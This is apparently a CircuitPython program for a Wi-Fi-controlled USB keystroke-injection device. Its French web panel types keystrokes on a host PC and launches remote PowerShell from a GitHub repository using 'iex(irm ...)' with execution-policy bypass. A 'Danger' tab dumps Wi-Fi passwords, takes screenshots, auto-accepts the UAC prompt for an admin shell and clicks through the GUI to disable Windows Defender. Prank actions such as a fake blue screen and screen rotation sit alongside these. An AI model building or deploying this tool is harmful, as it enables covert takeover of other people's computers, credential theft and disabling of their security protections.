import wifi
import socketpool
import usb_hid
import time
import random
from adafruit_hid.keyboard import Keyboard
from keyboard_layout_win_be import KeyboardLayout
from adafruit_hid.keycode import Keycode
from adafruit_hid.mouse import Mouse
from adafruit_hid.consumer_control import ConsumerControl
from adafruit_hid.consumer_control_code import ConsumerControlCode
from adafruit_httpserver import Server, Request, Response

# --- CONFIGURATION RESEAU ---
SSID = "Sender"
wifi.radio.start_ap(SSID)
HOST_IP = str(wifi.radio.ipv4_address_ap)

# --- PERIPHERIQUES HID ---
pool = socketpool.SocketPool(wifi.radio)
server = Server(pool, debug=False)
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayout(kbd)
mouse = Mouse(usb_hid.devices)
cc = ConsumerControl(usb_hid.devices)

GITHUB = "https://raw.github.com/IziPop/scripts/main/"


def press(*keys):
    kbd.press(*keys)
    kbd.release_all()


def press_delay(*keys, delay=0.05):
    kbd.press(*keys)
    time.sleep(delay)
    kbd.release_all()


def run_github(script_name):
    press(Keycode.WINDOWS, Keycode.R)
    time.sleep(1)
    layout.write('powershell -w 1 -ep bypass -c "iex(irm ' + GITHUB + script_name + '.ps1)"')
    time.sleep(0.3)
    press(Keycode.ENTER)


# --- DECODAGE URL ---
def url_decode(s):
    parts = []
    i = 0
    while i < len(s):
        if s[i] == '%' and i + 2 < len(s):
            parts.append(chr(int(s[i+1:i+3], 16)))
            i += 3
        elif s[i] == '+':
            parts.append(' ')
            i += 1
        else:
            parts.append(s[i])
            i += 1
    return "".join(parts)


# --- TOUCHES SPECIALES (pour le champ texte libre) ---
SPECIAL_KEYS = {
    "WIN": Keycode.WINDOWS, "ENTER": Keycode.ENTER, "ESC": Keycode.ESCAPE,
    "TAB": Keycode.TAB, "SPACE": Keycode.SPACE, "BACKSPACE": Keycode.BACKSPACE,
    "DELETE": Keycode.DELETE, "UP": Keycode.UP_ARROW, "DOWN": Keycode.DOWN_ARROW,
    "LEFT": Keycode.LEFT_ARROW, "RIGHT": Keycode.RIGHT_ARROW,
    "CTRL": Keycode.CONTROL, "ALT": Keycode.ALT, "SHIFT": Keycode.SHIFT,
    "F4": Keycode.F4,
}


def execute_message(message):
    i = 0
    while i < len(message):
        if message[i] == '[':
            end = message.find(']', i)
            if end != -1:
                keys = []
                for k in message[i+1:end].split('+'):
                    k = k.strip().upper()
                    if k in SPECIAL_KEYS:
                        keys.append(SPECIAL_KEYS[k])
                    elif len(k) == 1:
                        code = getattr(Keycode, k, None)
                        if code:
                            keys.append(code)
                if keys:
                    press_delay(*keys)
                i = end + 1
            else:
                layout.write(message[i])
                i += 1
        else:
            layout.write(message[i])
            i += 1


# --- RACCOURCIS CLAVIER SIMPLES ---
KEY_SHORTCUTS = {
    "winr":        (Keycode.WINDOWS, Keycode.R),
    "taskmanager": (Keycode.CONTROL, Keycode.SHIFT, Keycode.ESCAPE),
    "lock":        (Keycode.WINDOWS, Keycode.L),
    "explorer":    (Keycode.WINDOWS, Keycode.E),
    "desktop":     (Keycode.WINDOWS, Keycode.D),
    "altf4":       (Keycode.ALT, Keycode.F4),
    "taskvue":     (Keycode.WINDOWS, Keycode.TAB),
    "snapleft":    (Keycode.WINDOWS, Keycode.LEFT_ARROW),
    "snapright":   (Keycode.WINDOWS, Keycode.RIGHT_ARROW),
    "caps":        (Keycode.CAPS_LOCK,),
    "newdesktop":  (Keycode.CONTROL, Keycode.WINDOWS, Keycode.D),
    "desk1":       (Keycode.CONTROL, Keycode.WINDOWS, Keycode.LEFT_ARROW),
    "desk2":       (Keycode.CONTROL, Keycode.WINDOWS, Keycode.RIGHT_ARROW),
    "ctrlalth":    (Keycode.CONTROL, Keycode.ALT, Keycode.H),
    "ctrlaltj":    (Keycode.CONTROL, Keycode.ALT, Keycode.J),
    "ctrlaltk":    (Keycode.CONTROL, Keycode.ALT, Keycode.K),
    "ctrlaltl":    (Keycode.CONTROL, Keycode.ALT, Keycode.L),
    "ctrlaltp":    (Keycode.CONTROL, Keycode.ALT, Keycode.P),
    "ctrlaltn":    (Keycode.CONTROL, Keycode.ALT, Keycode.N),
}

# --- SCRIPTS GITHUB ---
GITHUB_SCRIPTS = {
    "bsod": "bsod",
    "rotate": "screen180",
    "unrotate": "screen360",
    "wifi": "wifi",
    "swapclick": "swapclick",
    "unswapclick": "unswapclick",
    "hidecursor": "hidecursor",
    "showcursor": "showcursor",
    "fakedesktop": "fakedesktop",
    "screenshot": "screenshot",
}

# --- MOUSE JIGGLE ---
jiggle_end_time = 0.0
_next_jiggle_time = 0.0


def jiggle_tick():
    global jiggle_end_time, _next_jiggle_time
    now = time.monotonic()
    if now >= jiggle_end_time or now < _next_jiggle_time:
        return

    total_x = random.randint(125, 180) * random.choice([-1, 1])
    total_y = random.randint(125, 180) * random.choice([-1, 1])
    steps = random.randint(16, 22)

    for i in range(steps):
        factor = (steps - i) / steps
        step_x = int(total_x / steps * factor * 1.5) or (1 if total_x > 0 else -1)
        step_y = int(total_y / steps * factor * 1.5) or (1 if total_y > 0 else -1)
        mouse.move(x=step_x, y=step_y)
        time.sleep(0.015)

    for i in range(steps):
        factor = (steps - i) / steps
        mouse.move(
            x=int(-total_x / steps * factor * 1.5),
            y=int(-total_y / steps * factor * 1.5),
        )
        time.sleep(0.015)

    _next_jiggle_time = now + random.uniform(5, 10)


# --- PAGE WEB ---
HTML_PAGE = """<!DOCTYPE html>
<html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,user-scalable=no">
<title>Terminal</title><style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#0a0a0f;color:#e0e0e0;font-family:-apple-system,system-ui,sans-serif;padding:16px;padding-bottom:100px}
.hd{text-align:center;padding:20px 0 16px}.hd h1{font-size:22px;font-weight:700;letter-spacing:2px;color:#fff}.hd h1 b{color:#0e6}
.st{display:inline-flex;align-items:center;gap:6px;margin-top:8px;font-size:13px;color:#888}
.sd{width:8px;height:8px;background:#0e6;border-radius:50%;animation:p 2s infinite}
@keyframes p{0%,100%{opacity:1}50%{opacity:.4}}
.is{background:#12121a;border:1px solid #1e1e2e;border-radius:12px;padding:16px;margin:16px 0}
.ir{display:flex;gap:8px}
.ir input[type=text]{flex:1;background:#0a0a0f;border:1px solid #2a2a3a;border-radius:8px;padding:12px 14px;color:#fff;font-size:16px;outline:0}
.ir input[type=text]:focus{border-color:#0e6}
.ir button{background:#0e6;color:#0a0a0f;border:0;border-radius:8px;padding:12px 20px;font-size:15px;font-weight:700;cursor:pointer;white-space:nowrap}
.io{display:flex;align-items:center;gap:16px;margin-top:10px;padding-left:2px}
.io label{display:flex;align-items:center;gap:6px;font-size:13px;color:#888;cursor:pointer}
.io input[type=checkbox]{accent-color:#0e6;width:16px;height:16px}
.kh{font-size:11px;color:#555;margin-top:10px;line-height:1.6}
.kh code{background:#1a1a2a;padding:2px 5px;border-radius:3px;color:#888;font-size:11px}
.tabs{display:flex;gap:4px;margin:20px 0 12px;overflow-x:auto}
.tab{flex-shrink:0;padding:8px 16px;border-radius:8px;font-size:13px;font-weight:600;color:#666;background:0 0;border:1px solid transparent;cursor:pointer}
.tab.a{color:#0e6;background:rgba(0,230,118,.08);border-color:rgba(0,230,118,.2)}
.pn{display:none}.pn.a{display:block}
.g{display:grid;grid-template-columns:repeat(2,1fr);gap:8px}.g.t{grid-template-columns:repeat(3,1fr)}
.b{display:flex;flex-direction:column;align-items:center;justify-content:center;gap:4px;background:#12121a;border:1px solid #1e1e2e;border-radius:10px;padding:14px 8px;cursor:pointer;text-decoration:none;color:#e0e0e0;-webkit-tap-highlight-color:transparent}
.b:active{background:#1a1a2e;border-color:#0e6;transform:scale(.97)}
.b .i{font-size:22px}.b .l{font-size:12px;font-weight:500;color:#aaa;text-align:center}
.b.d{border-color:#331a1a}.b.d:active{border-color:#f55}.b.d .l{color:#f55}
.b.ac{border-color:#1a1a33}.b.ac:active{border-color:#7c4dff}.b.ac .l{color:#b388ff}
.cd{background:#12121a;border:1px solid #1e1e2e;border-radius:12px;padding:16px;margin-top:8px}
.ct{font-size:13px;font-weight:600;color:#888;margin-bottom:12px;text-transform:uppercase;letter-spacing:1px}
.cd select{width:100%;background:#0a0a0f;border:1px solid #2a2a3a;border-radius:8px;padding:10px 12px;color:#fff;font-size:14px;outline:0;margin-bottom:10px;-webkit-appearance:none}
.ba{width:100%;background:rgba(0,230,118,.1);border:1px solid rgba(0,230,118,.2);border-radius:8px;padding:12px;color:#0e6;font-size:14px;font-weight:600;cursor:pointer}
.ba:active{background:rgba(0,230,118,.2)}
.hs{font-size:11px;color:#555;margin-top:2px}.hs.bd{color:#0e6}
.to{position:fixed;bottom:24px;left:50%;transform:translateX(-50%) translateY(80px);background:#1e1e2e;border:1px solid #2a2a3a;border-radius:10px;padding:10px 20px;font-size:14px;color:#0e6;opacity:0;transition:all .3s;z-index:100;pointer-events:none}
.to.s{opacity:1;transform:translateX(-50%) translateY(0)}
.sp{height:12px}
</style></head><body>
<div class="hd"><h1><b>&#9608;</b> TERMINAL</h1>
<div class="st"><div class="sd"></div><span><span id="cl">0</span> connecte(s)</span></div></div>
<div class="is"><form id="tf" onsubmit="return sT(event)">
<div class="ir"><input type=text id="mi" placeholder="Taper ici..." autocomplete=off autofocus>
<button type=submit>SEND</button></div>
<div class="io"><label><input type=checkbox id="ec" value=1> + Entree</label></div></form>
<div class="kh">Speciales: <code>[WIN]</code> <code>[ENTER]</code> <code>[ESC]</code> <code>[TAB]</code> <code>[BACKSPACE]</code> <code>[UP]</code> <code>[DOWN]</code><br>
Combos: <code>[WIN+R]</code> <code>[CTRL+C]</code> <code>[ALT+F4]</code> <code>[CTRL+SHIFT+ESC]</code></div></div>
<div class="tabs">
<div class="tab a" data-t="c">Controles</div>
<div class="tab" data-t="s">Scripts</div>
<div class="tab" data-t="a">Automation</div>
<div class="tab" data-t="h">Hotkey</div>
<div class="tab" data-t="d">Danger</div></div>
<div class="pn a" id="tc">
<div class="g t">
<a class="b" href="/shortcut?action=winr"><span class="i">&#9000;</span><span class="l">Win+R</span></a>
<a class="b" href="/shortcut?action=taskmanager"><span class="i">&#9881;</span><span class="l">Task Manager</span></a>
<a class="b" href="/shortcut?action=lock"><span class="i">&#128274;</span><span class="l">Lock</span></a>
<a class="b" href="/shortcut?action=explorer"><span class="i">&#128193;</span><span class="l">Explorer</span></a>
<a class="b" href="/shortcut?action=desktop"><span class="i">&#128421;</span><span class="l">Bureau</span></a>
<a class="b" href="/shortcut?action=altf4"><span class="i">&#10060;</span><span class="l">Fermer</span></a>
<a class="b" href="/shortcut?action=taskvue"><span class="i">&#128065;</span><span class="l">Task View</span></a>
<a class="b" href="/shortcut?action=caps"><span class="i">&#128288;</span><span class="l">Caps Lock</span></a>
<a class="b ac" href="/shortcut?action=disco"><span class="i">&#127752;</span><span class="l">Disco Brightness</span></a>
</div><div class="sp"></div>
<div class="g">
<a class="b" href="/shortcut?action=snapleft"><span class="i">&#9664;</span><span class="l">Snap gauche</span></a>
<a class="b" href="/shortcut?action=snapright"><span class="i">&#9654;</span><span class="l">Snap droite</span></a>
</div><div class="sp"></div>
<div class="g t">
<a class="b" href="/shortcut?action=mouse"><span class="i">&#128433;</span><span class="l">Move</span></a>
<a class="b" href="/shortcut?action=left_click"><span class="i">&#128072;</span><span class="l">Clic G</span></a>
<a class="b" href="/shortcut?action=right_click"><span class="i">&#128073;</span><span class="l">Clic D</span></a>
</div><div class="sp"></div>
<div class="g">
<a class="b ac" href="/shortcut?action=vol_max"><span class="i">&#128266;</span><span class="l">Volume MAX</span></a>
<a class="b ac" href="/shortcut?action=vol_zero"><span class="i">&#128263;</span><span class="l">Volume OFF</span></a>
</div></div>
<div class="pn" id="ts">
<div class="g">
<a class="b" href="/shortcut?action=bsod"><span class="i">&#128165;</span><span class="l">Blue Screen</span></a>
<a class="b" href="/shortcut?action=fakedesktop"><span class="i">&#127912;</span><span class="l">Fake Desktop</span></a>
<a class="b" href="/shortcut?action=rotate"><span class="i">&#128260;</span><span class="l">Rotate 180</span></a>
<a class="b" href="/shortcut?action=unrotate"><span class="i">&#8617;</span><span class="l">Unrotate</span></a>
<a class="b" href="/shortcut?action=swapclick"><span class="i">&#128284;</span><span class="l">Swap Click</span></a>
<a class="b" href="/shortcut?action=unswapclick"><span class="i">&#128285;</span><span class="l">Unswap Click</span></a>
<a class="b" href="/shortcut?action=hidecursor"><span class="i">&#128065;</span><span class="l">Hide Cursor</span></a>
<a class="b" href="/shortcut?action=showcursor"><span class="i">&#128433;</span><span class="l">Show Cursor</span></a>
</div>
<div class="cd"><div class="ct">Fond d'ecran</div>
<select id="ws"><option value="">-- Choisir --</option>
<option value="base">Reset (Windows)</option><option value="basetroll">Reset ?</option>
<option value="louis">Louis</option><option value="csm">Chainsaw Man</option></select>
<button class="ba" onclick="sW()">Appliquer</button></div></div>
<div class="pn" id="ta">
<div class="cd"><div class="ct">Mouse Jiggle</div>
<select id="js"><option value="0">Desactive</option>
<option value="60">1 Min</option><option value="300">5 Min</option>
<option value="900">15 Min</option><option value="3600">1h</option>
<option value="7200">2h</option><option value="14400">4h</option></select>
<button class="ba" onclick="sJ()">Lancer</button></div></div>
<div class="pn" id="td">
<div class="g">
<a class="b d" href="/shortcut?action=admin"><span class="i">&#9876;</span><span class="l">Admin CMD</span></a>
<a class="b d" href="/shortcut?action=wifi"><span class="i">&#128272;</span><span class="l">WiFi Passwords</span></a>
<a class="b d" href="/shortcut?action=screenshot"><span class="i">&#128247;</span><span class="l">Screenshot</span></a>
<a class="b d" href="/shortcut?action=nodefender"><span class="i">&#128737;</span><span class="l">No Defender</span></a>
</div></div>
<div class="pn" id="th">
<div class="g t">
<a class="b" href="/shortcut?action=newdesktop"><span class="i">&#10010;</span><span class="l">New Desktop</span></a>
<a class="b" href="/shortcut?action=desk1"><span class="i">&#9664;</span><span class="l">Bureau 1</span></a>
<a class="b" href="/shortcut?action=desk2"><span class="i">&#9654;</span><span class="l">Bureau 2</span></a>
</div><div class="sp"></div>
<div class="cd"><div class="ct">1ere Hotkey (Ctrl+Alt+H)</div>
<select id="hs1"><option value="">-- Script --</option>
<option value="hidecursor">Hide Cursor</option><option value="showcursor">Show Cursor</option>
<option value="swapclick">Swap Click</option><option value="unswapclick">Unswap Click</option>
<option value="screen180">Rotate 180</option><option value="screen360">Unrotate</option>
<option value="fakedesktop">Fake Desktop</option><option value="bsod">Blue Screen</option><option value="screenshot">Screenshot</option></select>
<button class="ba" onclick="sHK(1)">Setup</button></div>
<div class="sp"></div>
<div class="cd"><div class="ct">Autre Hotkey</div>
<div style="display:flex;gap:8px;margin-bottom:10px">
<select id="hk" style="width:40%">
<option value="0x4A">Ctrl+Alt+J</option><option value="0x4B">Ctrl+Alt+K</option>
<option value="0x4C">Ctrl+Alt+L</option><option value="0x50">Ctrl+Alt+P</option>
<option value="0x4E">Ctrl+Alt+N</option></select>
<select id="hs2" style="width:60%"><option value="">-- Script --</option>
<option value="hidecursor">Hide Cursor</option><option value="showcursor">Show Cursor</option>
<option value="swapclick">Swap Click</option><option value="unswapclick">Unswap Click</option>
<option value="screen180">Rotate 180</option><option value="screen360">Unrotate</option>
<option value="fakedesktop">Fake Desktop</option><option value="bsod">Blue Screen</option><option value="screenshot">Screenshot</option></select></div>
<button class="ba" onclick="sHK(0)">Setup</button></div>
<div class="sp"></div>
<div class="cd"><div class="ct">Hotkeys actives</div>
<div class="g t">
<a class="b" href="/shortcut?action=ctrlalth"><span class="l">Ctrl+Alt+H</span><span class="hs" id="sh">Not bound</span></a>
<a class="b" href="/shortcut?action=ctrlaltj"><span class="l">Ctrl+Alt+J</span><span class="hs" id="sj">Not bound</span></a>
<a class="b" href="/shortcut?action=ctrlaltk"><span class="l">Ctrl+Alt+K</span><span class="hs" id="sk">Not bound</span></a>
<a class="b" href="/shortcut?action=ctrlaltl"><span class="l">Ctrl+Alt+L</span><span class="hs" id="sl">Not bound</span></a>
<a class="b" href="/shortcut?action=ctrlaltp"><span class="l">Ctrl+Alt+P</span><span class="hs" id="sp">Not bound</span></a>
<a class="b" href="/shortcut?action=ctrlaltn"><span class="l">Ctrl+Alt+N</span><span class="hs" id="sn">Not bound</span></a>
</div></div></div>
<div class="to" id="to"></div>
<script>
document.querySelectorAll('.tab').forEach(function(t){t.addEventListener('click',function(){
document.querySelectorAll('.tab').forEach(function(x){x.classList.remove('a')});
document.querySelectorAll('.pn').forEach(function(x){x.classList.remove('a')});
t.classList.add('a');document.getElementById('t'+t.dataset.t).classList.add('a')})});
function sO(m){var t=document.getElementById('to');t.textContent=m;t.classList.add('s');setTimeout(function(){t.classList.remove('s')},1500)}
document.querySelectorAll('a.b[href^="/shortcut"]').forEach(function(a){a.addEventListener('click',function(e){e.preventDefault();fetch(this.href).then(function(){sO('OK')})})});
function sT(e){e.preventDefault();var m=document.getElementById('mi').value;if(!m)return false;var en=document.getElementById('ec').checked?'1':'0';fetch('/type?message='+encodeURIComponent(m)+'&enter='+en).then(function(){sO('Envoye');document.getElementById('mi').value=''});return false}
function sW(){var i=document.getElementById('ws').value;if(!i){sO('Choisis une image');return}fetch('/shortcut?action=wallpaper&file='+i).then(function(){sO('OK')})}
function sJ(){var d=document.getElementById('js').value;fetch('/jiggle?duration='+d).then(function(){sO(d=='0'?'Jiggle OFF':'Jiggle ON')})}
var vk2k={'0x48':'h','0x4A':'j','0x4B':'k','0x4C':'l','0x50':'p','0x4E':'n'};
function sHK(f){var s,v;if(f){s=document.getElementById('hs1').value;v='0x48'}else{s=document.getElementById('hs2').value;v=document.getElementById('hk').value}if(!s){sO('Choisis un script');return}fetch('/hotkey?script='+s+'&vk='+v+'&first='+f).then(function(){sO('Hotkey active!');var e=document.getElementById('s'+vk2k[v]);if(e){e.textContent=s;e.classList.add('bd')}})}
setInterval(function(){fetch('/clients').then(function(r){return r.text()}).then(function(n){document.getElementById('cl').innerText=n}).catch(function(){})},3000);
</script></body></html>"""


# === ROUTES ===

@server.route("/")
def base(request: Request):
    return Response(request, HTML_PAGE, content_type="text/html")


@server.route("/clients")
def clients(request: Request):
    try:
        nb = len(wifi.radio.stations_ap)
    except Exception:
        nb = 0
    return Response(request, str(nb), content_type="text/plain")


@server.route("/jiggle")
def jiggle(request: Request):
    global jiggle_end_time, _next_jiggle_time
    try:
        duration = int(request.query_params.get("duration", "0"))
    except ValueError:
        duration = 0

    now = time.monotonic()
    if duration > 0:
        jiggle_end_time = now + duration
        _next_jiggle_time = now
    else:
        jiggle_end_time = 0.0

    return Response(request, "OK", content_type="text/plain")


@server.route("/type")
def type_on_pc(request: Request):
    message = url_decode(request.query_params.get("message", ""))
    enter = request.query_params.get("enter", "0")
    if message:
        execute_message(message)
        if enter == "1":
            press(Keycode.ENTER)
        return Response(request, "OK", content_type="text/plain")
    return Response(request, "ERREUR", content_type="text/plain")


@server.route("/shortcut")
def shortcut(request: Request):
    action = request.query_params.get("action", "")

    # Raccourcis clavier simples (dict lookup)
    if action in KEY_SHORTCUTS:
        press(*KEY_SHORTCUTS[action])

    # Scripts GitHub
    elif action in GITHUB_SCRIPTS:
        run_github(GITHUB_SCRIPTS[action])

    # --- ACTIONS SPECIALES ---
    elif action == "mouse":
        mouse.move(
            x=random.randint(15, 40) * random.choice([-1, 1]),
            y=random.randint(15, 40) * random.choice([-1, 1]),
        )
    elif action == "left_click":
        mouse.click(Mouse.LEFT_BUTTON)
    elif action == "right_click":
        mouse.click(Mouse.RIGHT_BUTTON)

    elif action == "vol_max":
        for _ in range(50):
            cc.send(ConsumerControlCode.VOLUME_INCREMENT)
            time.sleep(0.01)
    elif action == "vol_zero":
        for _ in range(50):
            cc.send(ConsumerControlCode.VOLUME_DECREMENT)
            time.sleep(0.01)

    elif action == "disco":
        for _ in range(10):
            for _ in range(5):
                cc.send(ConsumerControlCode.BRIGHTNESS_INCREMENT)
            time.sleep(0.05)
            for _ in range(5):
                cc.send(ConsumerControlCode.BRIGHTNESS_DECREMENT)
            time.sleep(0.05)

    elif action == "admin":
        press(Keycode.WINDOWS, Keycode.R)
        time.sleep(0.5)
        layout.write("cmd")
        time.sleep(0.2)
        press(Keycode.CONTROL, Keycode.SHIFT, Keycode.ENTER)
        # ALT+O = "Oui" sur le popup UAC en francais
        time.sleep(1.5)
        press(Keycode.ALT, Keycode.O)

    elif action == "nodefender":
        press(Keycode.CONTROL, Keycode.ESCAPE)
        time.sleep(1)
        layout.write("virus protection")
        time.sleep(1)
        press(Keycode.ENTER)
        time.sleep(2)
        for _ in range(4):
            press(Keycode.TAB)
            time.sleep(0.1)
        press(Keycode.ENTER)
        time.sleep(1)
        press(Keycode.SPACE)
        time.sleep(1.5)
        press(Keycode.ALT, Keycode.O)
        time.sleep(0.5)
        press(Keycode.ALT, Keycode.F4)

    elif action == "wallpaper":
        file = request.query_params.get("file", "")
        if file:
            run_github("wallpaper-" + file)

    return Response(request, "OK", content_type="text/plain")


@server.route("/hotkey")
def hotkey(request: Request):
    script = request.query_params.get("script", "")
    vk = request.query_params.get("vk", "0x48")
    first = request.query_params.get("first", "0")

    if not script:
        return Response(request, "ERREUR", content_type="text/plain")

    if first == "1":
        press(Keycode.CONTROL, Keycode.WINDOWS, Keycode.D)
    else:
        press(Keycode.CONTROL, Keycode.WINDOWS, Keycode.RIGHT_ARROW)
    time.sleep(1)

    press(Keycode.WINDOWS, Keycode.R)
    time.sleep(1)
    cmd = 'powershell -w 1 -ep bypass -c "$vk=' + vk + ";$url='" + GITHUB + script + ".ps1';iex(irm " + GITHUB + 'hotkey.ps1)"'
    layout.write(cmd)
    time.sleep(0.3)
    press(Keycode.ENTER)
    time.sleep(1.5)

    for _ in range(3):
        press(Keycode.CONTROL, Keycode.WINDOWS, Keycode.LEFT_ARROW)
        time.sleep(0.2)

    return Response(request, "OK", content_type="text/plain")


# --- LANCEMENT ---
print(f"Pret ! Connecte-toi au WiFi '{SSID}' puis va sur http://{HOST_IP}")
server.start(HOST_IP)

while True:
    server.poll()
    jiggle_tick()
    time.sleep(0.01)
